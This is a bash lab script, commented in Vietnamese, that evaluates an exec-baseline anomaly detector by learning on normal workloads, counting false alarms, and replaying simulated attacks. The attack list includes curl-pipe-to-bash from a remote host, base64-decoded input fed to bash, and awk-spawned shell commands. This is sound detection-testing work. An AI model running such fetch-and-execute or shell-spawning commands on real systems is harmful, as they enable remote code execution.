#!/usr/bin/env bash
# Thí nghiệm cho lớp baseline (học thói quen exec), ba pha tách biệt:
#   1. học trên tải bình thường A
#   2. đo báo nhầm trên tải bình thường B (khác A)
#   3. đo phát hiện trên các bài tấn công (ART qua web server, dịch vụ bị chiếm)
# Cần root (fanotify) và mạng cho pip/npm/ART. Chỉ chạy trong container/VM bỏ đi được.
# Dùng: lab/baseline-experiment.sh <khien-bin> <thư-mục-kết-quả> [giây-học]
set -u
K=$(realpath "$1"); O=$2; LEARN=${3:-90}; mkdir -p "$O"; O=$(realpath "$O")
[ "$(id -u)" = 0 ] || { echo "cần root"; exit 1; }
REPO=$(cd "$(dirname "$0")/../.." && pwd)
L=/usr/local/lib/khien-lab; mkdir -p $L
cp /bin/bash $L/nginx; cp /bin/bash $L/backupd
W=$(mktemp -d); trap 'pkill -f "$L/backupd"; rm -rf "$W"' EXIT
mkdir -p $W/data && seq 1 2000 > $W/data/a.txt

# Dịch vụ giả "backupd": việc bình thường của nó là tar + gzip + date.
backupd_loop() { $L/backupd -c "while true; do tar cf $W/b.tar -C $W data; gzip -f $W/b.tar; date >/dev/null; sleep 0.5; done"; }
backupd_loop & BK=$!

work_a() { # tải bình thường A: dùng để học
  ( cd $W && git clone -q "$REPO" a && cd a/khien && cargo build -q --release ) >/dev/null 2>&1
  ( cd $W && git init -q g && cd g && echo x > f && git add f && git -c user.email=a@b -c user.name=n commit -qm m && git log --oneline ) >/dev/null 2>&1
  pip download -q --no-deps -d $W/pip six >/dev/null 2>&1
  ( mkdir -p $W/n && cd $W/n && npm init -y && npm i -s left-pad ) >/dev/null 2>&1
  python3 -m venv $W/venv >/dev/null 2>&1; $W/venv/bin/python -c "print(1)" >/dev/null
  echo 'int main(){return 0;}' | gcc -x c -o $W/hello - && $W/hello
  apt-get install -y --reinstall -qq tree >/dev/null 2>&1
  find /usr/share/doc -name "*.gz" | head -100 | xargs zcat >/dev/null 2>&1
}
work_b() { # tải bình thường B: khác A, để đo báo nhầm
  ( cd $W/a/khien && cargo test -q --release --lib >/dev/null 2>&1 )
  ( cd $W/g && git status && git diff HEAD && echo y >> f && git -c user.email=a@b -c user.name=n commit -qam m2 ) >/dev/null 2>&1
  pip download -q --no-deps -d $W/pip2 idna >/dev/null 2>&1
  ( cd $W/n && node -e "console.log(require('left-pad')('x',3))" && npm ls ) >/dev/null 2>&1
  $W/venv/bin/python -c "import json,subprocess;subprocess.run(['true'])" >/dev/null
  echo 'int main(){return 1;}' | gcc -x c -o $W/hello2 - ; $W/hello2
  apt-get install -y --reinstall -qq less >/dev/null 2>&1
  tar czf $W/docs.tgz -C /usr/share/doc tree 2>/dev/null; sort $W/data/a.txt | uniq | wc -l >/dev/null
}
work_c() { # tải bình thường C: chưa từng nhìn khi chỉnh ngưỡng; phép đo báo nhầm cuối
  ( cd $W && git clone -q "$REPO" c && cd c && git log --stat -3 && git branch -a ) >/dev/null 2>&1
  ( cd $W/c/khien && cargo doc -q --no-deps --lib >/dev/null 2>&1 )
  $W/venv/bin/pip install -q --no-deps $W/pip/six-*.whl >/dev/null 2>&1
  printf 'all:\n\techo hi > $(CURDIR)/out.txt\n\tcat $(CURDIR)/out.txt\n' > $W/Makefile; make -s -C $W >/dev/null 2>&1
  apt-get install -y --reinstall -qq file >/dev/null 2>&1
  ( cd $W/n && node -e "require('child_process').execFileSync('ls')" ) >/dev/null 2>&1
  tar cJf $W/d.txz -C $W data 2>/dev/null; xz -t $W/d.txz; md5sum $W/data/a.txt >/dev/null
  python3 -c "import os; os.system('uname -a > /dev/null')"
}
attacks() { # mỗi dòng: nhãn::lệnh
  cat <<'X'
web: sh chạy script /tmp::NGINX -c 'echo id > /tmp/art.sh; sh /tmp/art.sh; true'
web: curl | bash::NGINX -c 'curl -sS https://raw.githubusercontent.com/redcanaryco/atomic-red-team/master/atomics/T1059.004/src/echo-art-fish.sh | bash; true'
web: base64 | bash::NGINX -c 'echo -n id | base64 -d | /bin/bash; true'
web: awk sinh shell::NGINX -c 'awk "BEGIN{system(\"id\")}"; true'
web: yes đốt CPU::NGINX -c 'yes | head -c 50000000 > /dev/null; true'
backupd bị chiếm: curl tải payload::BACKUPD -c 'curl -sS -o /dev/null https://example.com; true'
backupd bị chiếm: sinh shell::BACKUPD -c 'sh -c id; true'
backupd bị chiếm: chạy file /tmp::BACKUPD -c 'cp /bin/true /tmp/upd && /tmp/upd; rm -f /tmp/upd; true'
backupd bị chiếm: python::BACKUPD -c 'python3 -c 1; true'
X
}

echo "pha 1: học $LEARN giây"
"$K" baseline learn / --secs "$LEARN" --out "$O/model.json" > "$O/learn.txt" 2>&1 & LP=$!
work_a; wait $LP; cat "$O/learn.txt"

for mode in thuong strict dichvu; do
  case $mode in
    thuong) flag="" ;;
    strict) flag="--strict" ;;
    dichvu) flag="--only backupd,nginx" ;;  # chỉ canh dịch vụ có hành vi hẹp
  esac
  for w in b c; do
    echo "pha 2 ($mode): tải bình thường ${w^^}"
    "$K" baseline watch / --model "$O/model.json" $flag > "$O/fp-$mode-$w.log" 2>&1 </dev/null & WP=$!; sleep 0.5
    work_$w; sleep 1; kill $WP; wait $WP 2>/dev/null
    echo "  báo nhầm: $(grep -c '^\[BẤT' "$O/fp-$mode-$w.log") cặp"
  done
  echo "pha 3 ($mode): tấn công"
  : > "$O/det-$mode.tsv"
  while IFS= read -r line; do
    label=${line%%::*}; cmd=${line#*::}
    cmd=${cmd//NGINX/$L/nginx}; cmd=${cmd//BACKUPD/$L/backupd}
    "$K" baseline watch / --model "$O/model.json" $flag > "$O/one.log" 2>&1 </dev/null & WP=$!; sleep 0.4
    # </dev/null: không để lệnh tấn công nuốt stdin của vòng lặp (danh sách bài).
    (cd /tmp && bash -c "$cmd") >/dev/null 2>&1 </dev/null; sleep 0.4; kill $WP; wait $WP 2>/dev/null
    hit=$(grep '^\[BẤT' "$O/one.log" | sed -E 's/^\[BẤT THƯỜNG\] ([^ ]+ -> [^ ]+).*/\1/' | grep -v "^backupd -> \(tar\|gzip\|date\|sleep\)@" | head -3 | tr '\n' ';')
    printf '%s\t%s\n' "$label" "${hit:--}" >> "$O/det-$mode.tsv"
  done < <(attacks)
  awk -F'\t' '{n++; if($2!="-") d++} END{print "  phát hiện: " d "/" n}' "$O/det-$mode.tsv"
done
